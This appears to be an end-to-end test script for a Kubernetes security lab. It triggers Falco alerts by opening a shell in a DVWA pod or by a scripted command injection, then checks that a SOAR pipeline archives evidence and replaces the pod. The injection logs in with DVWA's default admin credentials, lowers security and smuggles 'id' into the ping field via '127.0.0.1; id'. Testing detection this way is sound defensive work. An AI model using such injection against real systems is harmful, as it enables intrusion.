"""Trigger a real Falco event and observe the response; no direct action API calls."""
import datetime as dt
import json
from pathlib import Path
import pty
import subprocess
import sys
import time

ROOT=Path('/home/ubuntu/kubernetes_project')
start=dt.datetime.now(dt.timezone.utc).isoformat()
pod=json.loads(subprocess.check_output(['kubectl','get','pods','-n','lab-dev','-l','app=dvwa','-o','json']))['items'][0]
old_uid=pod['metadata']['uid']
print('Test reel : shell dans',pod['metadata']['name'],'UID',old_uid,flush=True)
scenario=sys.argv[1] if len(sys.argv)>1 else 'shell'
if scenario=='shell':
    status=pty.spawn(['kubectl','exec','-it','-n','lab-dev',pod['metadata']['name'],'--','/bin/sh','-c','id'])
    if status != 0:
        raise SystemExit('Le declenchement du shell a echoue')
elif scenario=='web-injection':
    code=r'''
import http.cookiejar,urllib.request,urllib.parse
from html.parser import HTMLParser
base='http://dvwa.lab-dev.svc.cluster.local/'
opener=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
class Token(HTMLParser):
 def __init__(self): super().__init__(); self.token=None
 def handle_starttag(self,tag,attrs):
  a=dict(attrs)
  if tag=='input' and a.get('name')=='user_token': self.token=a.get('value')
def get(path):
 html=opener.open(base+path,timeout=10).read().decode()
 p=Token();p.feed(html);return html,p.token
def post(path,fields):
 return opener.open(base+path,urllib.parse.urlencode(fields).encode(),timeout=15).read().decode()
_,token=get('login.php')
html=post('login.php',{'username':'admin','password':'password','Login':'Login','user_token':token or ''})
if 'Login failed' in html: raise SystemExit('Le compte de test par defaut DVWA ne fonctionne pas')
_,token=get('security.php')
post('security.php',{'security':'low','seclev_submit':'Submit','user_token':token or ''})
_,token=get('vulnerabilities/exec/')
html=post('vulnerabilities/exec/',{'ip':'127.0.0.1; id','Submit':'Submit','user_token':token or ''})
if 'uid=33(www-data)' not in html: raise SystemExit('Injection non confirmee')
print('PASS : injection HTTP DVWA, uid=33(www-data), session de test dediee')
'''
    subprocess.run(['kubectl','exec','-n','soar','deployment/response-api','--','python','-c',code],check=True)
else:
    raise SystemExit('Scenario inconnu')

inspect=r'''import sqlite3,json,sys
c=sqlite3.connect('/data/incidents.sqlite')
row=c.execute('SELECT record FROM incidents WHERE uid=?',(sys.argv[1],)).fetchone()
if row:
 r=json.loads(row[0]); print(json.dumps({k:r.get(k) for k in ('id','uid','pod','stage','error','newPod','newPodUid','archiveSha256','archivePath','environment','createdAt','updatedAt')}))
else: print('{}')
c.close()
'''
last=None
report={}
deadline=time.time()+220
while time.time()<deadline:
    try:
        raw=subprocess.check_output(['kubectl','exec','-n','soar','deployment/response-api','--','python','-c',inspect,old_uid],stderr=subprocess.DEVNULL)
    except subprocess.CalledProcessError:
        time.sleep(3)
        continue
    report=json.loads(raw)
    if report.get('stage') != last:
        print(json.dumps(report),flush=True)
        last=report.get('stage')
    if report.get('stage') in ('complete','failed','rejected'):
        break
    time.sleep(4)
report['testStartedAt']=start
report['scenario']=scenario
out=ROOT/'reports/soar-e2e-result.json'
out.write_text(json.dumps(report,indent=2))
(ROOT/('reports/soar-e2e-'+scenario+'-result.json')).write_text(json.dumps(report,indent=2))
print('Rapport:',out,flush=True)
if report.get('stage')!='complete':
    raise SystemExit('Reponse non terminee : consulter les journaux et le rapport')
assert report['newPodUid']!=old_uid
print('PASS : alerte reelle -> preuves archivees -> UID remplace -> service retabli',flush=True)
